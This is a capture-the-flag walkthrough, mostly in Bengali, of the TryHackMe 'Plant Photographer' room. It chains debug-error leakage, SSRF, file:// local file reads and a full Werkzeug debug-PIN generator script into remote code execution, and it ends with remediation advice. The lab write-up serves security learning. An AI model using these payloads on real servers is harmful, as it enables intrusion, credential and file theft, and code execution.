
# 🌿 TryHackMe: Plant Photographer – Walkthrough & Writeup

## 📋 Room Information

- **Platform:** TryHackMe
- **Room Name:** Plant Photographer
- **Difficulty:** Hard
- **Category / Domain:** Web Exploitation / SSRF / Remote Code Execution (RCE)
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** `Nmap`, `cURL` / `Burp Suite`, `FFUF` / `Gobuster`, `Python` (Werkzeug Console PIN Generator)

## 📌 Room Overview

## 📌 Room Overview

* **Room Name:** 
* **Room URL:** [TryHackMe - Plant Photographer](https://tryhackme.com/room/plantphotographer)
* **Target Tech Stack:** Python 3.10.7, Flask, Werkzeug 0.16.0
* **Key Vulnerabilities:** Verbose Error Disclosure, Server-Side Request Forgery (SSRF), Arbitrary Local File Read (`file://` wrapper bypass), Werkzeug Debug PIN Bypass (RCE)

### 📖 Scenario
একজন বোটানিস্ট ও ফটোগ্রাফার তার দুর্লভ গাছের ছবির পোর্টফোলিও দেখানোর জন্য স্ক্র্যাচ থেকে একটি ওয়েবসাইট তৈরি করেছেন। আমাদের কাজ হলো অ্যাপ্লিকেশনটির সিকিউরিটি অডিট করা, ব্যাকএন্ডের দুর্বলতাগুলো খুঁজে বের করা এবং সিস্টেমের ভেতরে লুকানো ফ্ল্যাগগুলো সংগ্রহ করা।

---

## 🛠️ Methodology & Attack Chain

1. **Reconnaissance & Enumeration:** পোর্ট স্ক্যানিং এবং ডিরেক্টরি ব্রুটফোর্সিংয়ের মাধ্যমে লুকানো এন্ডপয়েন্ট খুঁজে বের করা।
2. **Error-Based Information Disclosure:** `/download` এন্ডপয়েন্টে ভুল প্যারামিটার পাঠিয়ে ডিবাগ এরর থেকে API Key ও ফাইল পাথ বের করা।
3. **SSRF & Arbitrary File Read:** `file://` প্রোটোকল এবং URL-encoded fragment (`%23`) ব্যবহার করে লোকাল ফাইল রিড করা।
4. **Werkzeug Debug PIN Generation & RCE:** সিস্টেম ইনফরমেশন (MAC address, Machine ID, Path) সংগ্রহ করে Werkzeug PIN জেনারেট করা এবং Remote Code Execution (RCE) অর্জন করা।

---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning
প্রথমে `nmap` ব্যবহার করে টার্গেট মেশিনের ওপেন পোর্ট এবং সার্ভিসগুলো চিহ্নিত করা হয়:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

**Findings:**
* `22/tcp` — OpenSSH
* `80/tcp` — HTTP (Werkzeug/0.16.0 Python/3.10.7)

![Nmap Scan Result](PoC/01_nmap_scan.png)

### Directory Enumeration
ওয়েব অ্যাপ্লিকেশনের লুকানো পাথগুলো খুঁজে বের করতে `gobuster` বা `ffuf` চালানো হয়:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -t 50
```

**Discovered Endpoints:**
* `/admin` — শুধুমাত্র `localhost` থেকে অ্যাক্সেসযোগ্য।
* `/console` — Werkzeug Interactive Debugger (PIN দ্বারা সুরক্ষিত)।
* `/download` — ফাইল ডাউনলোড ফিচার।

![Directory Enumeration](PoC/02_gobuster.png)

---

## 💥 2. Error Disclosure & Flag 1

`/download` এন্ডপয়েন্টে প্যারামিটার অ্যানালাইসিস করার সময় (যেমন `url` বা `file` প্যারামিটারে ইনভ্যালিড ইনপুট দিলে) অ্যাপ্লিকেশনটি Flask-এর ডিবাগ মোড অন থাকায় বিস্তারিত Traceback এরর দেখায়।

```http
GET /download?url=invalid_input HTTP/1.1
Host: <TARGET_IP>
```

**Key Findings from Traceback:**
* অ্যাপ্লিকেশনের সোর্স কোড পাথ ও স্ট্রাকচার ফাঁস হয়।
* ইন্টারনাল স্টোরেজ সার্ভিসের সাথে যোগাযোগের **API Key** এবং **Flag 1** পাওয়া যায়।

> **Flag 1:** `THM{REDACTED}`

![Error Disclosure](PoC/03_error_disclosure.png)

---

## 🌐 3. SSRF Exploitation & Flag 2

`/download` এন্ডপয়েন্টটি ব্যাকএন্ড থেকে ইউজারের দেওয়া URL ফেচ করে, যা **Server-Side Request Forgery (SSRF)** দুর্বলতা তৈরি করে। এর মাধ্যমে লোকালহোস্টে সীমাবদ্ধ `/admin` পেজটি অ্যাক্সেস করা সম্ভব হয়:

```bash
curl "http://<TARGET_IP>/download?url=http://127.0.0"
```

এর রেসপন্স থেকে অ্যাডমিন প্যানেলের তথ্য এবং **Flag 2** পাওয়া যায়।

> **Flag 2:** `THM{REDACTED}`

![SSRF Admin Access](PoC/04_ssrf_admin.png)

---

## 📂 4. Local File Read via `file://` & Fragment Bypass

ব্যাকএন্ড কোডে নির্দিষ্ট এক্সটেনশন বা পাথ কনক্যাটেনেশন বাইপাস করার জন্য URL-encoded হ্যাশ/ফ্র্যাগমেন্ট (`%23`) এবং `file://` প্রোটোকল ব্যবহার করে আর্বিট্রারি লোকাল ফাইল রিড (LFI) করা হয়:

```bash
curl "http://<TARGET_IP>/download?url=file:///etc/passwd%23"
```

### Gathering Data for Werkzeug PIN
`/console` আনলক করার জন্য প্রয়োজনীয় সিস্টেম ভেরিয়েবলগুলো একই পদ্ধতিতে সংগ্রহ করা হয়:

1. **Username:** `/etc/passwd` এবং `/proc/self/environ` থেকে প্রাপ্ত।
2. **Module Name:** `flask.app`
3. **App Name:** `Flask`
4. **Flask `app.py` Path:** এরর ট্রেসব্যাক থেকে প্রাপ্ত (যেমন: `/usr/local/lib/python3.10/site-packages/flask/app.py`)।
5. **Network Interface & MAC Address:**
   * ইন্টারফেস নাম: `file:///proc/net/arp%23` (যেমন: `eth0`)
   * MAC Address: `file:///sys/class/net/eth0/address%23` (Hex থেকে Decimal-এ রূপান্তরিত)।
6. **Machine ID:** `file:///etc/machine-id%23` এবং `file:///proc/sys/kernel/random/boot_id%23` থেকে প্রাপ্ত।

![Local File Read](PoC/05_lfi_files.png)

---

## 🔓 5. Werkzeug Console PIN Bypass & RCE (Flag 3)

Werkzeug 0.16.0 ভার্সনে PIN জেনারেশনের জন্য **MD5** হ্যাশিং অ্যালগরিদম ব্যবহৃত হয়। সংগৃহীত তথ্যগুলো দিয়ে নিচের পাইথন স্ক্রিপ্টের মাধ্যমে সঠিক PIN জেনারেট করা হয়:

```python
import hashlib
from itertools import chain

probably_public_bits = [
    '<USERNAME>',  # e.g., jay
    'flask.app',
    'Flask',
    '<PATH_TO_FLASK_APP_PY>'
]

private_bits = [
    '<MAC_ADDRESS_DECIMAL>',  # e.g., str(int('02:42:ac:11:00:02'.replace(':', ''), 16))
    '<MACHINE_ID>'
]

h = hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(f"Generated PIN: {rv}")
```

### Achieving Remote Code Execution
1. `http://<TARGET_IP>/console` এ গিয়ে জেনারেট করা PIN ইনপুট দেওয়া হয়।
2. ইন্টারঅ্যাক্টিভ পাইথন শেল আনলক হওয়ার পর OS কমান্ড এক্সিকিউট করে চূড়ান্ত ফ্ল্যাগ সংগ্রহ করা হয়:

```python
import os
print(os.popen('id; ls -la; cat /root/flag.txt').read())
```

> **Flag 3:** `THM{REDACTED}`

![Werkzeug RCE](PoC/06_werkzeug_rce.png)

---

## 🛡️ Remediation & Security Recommendations

* **Disable Debug Mode in Production:** প্রোডাকশন এনভায়রনমেন্টে কখনোই Flask-এর `debug=True` চালু রাখা উচিত নয়।
* **Input Validation & Allowlisting (SSRF Mitigation):** ইউজারের ইনপুট করা URL-এ `file://`, `gopher://` ইত্যাদি স্কিম ব্লক করতে হবে এবং শুধুমাত্র অনুমোদিত ডোমেইন/IP Allowlist করতে হবে।
* **Strict Path Sanitization:** ফাইল ডাউনলোডের ক্ষেত্রে ইউজার ইনপুট সরাসরি ফাইল পাথ বা URL-এ যুক্ত না করে নিরাপদ ম্যাপিং ব্যবহার করতে হবে।

---

## 👤 Author
* **Author:** [Your Name / Handle]
* **Certifications:** CCNA | MTCNA
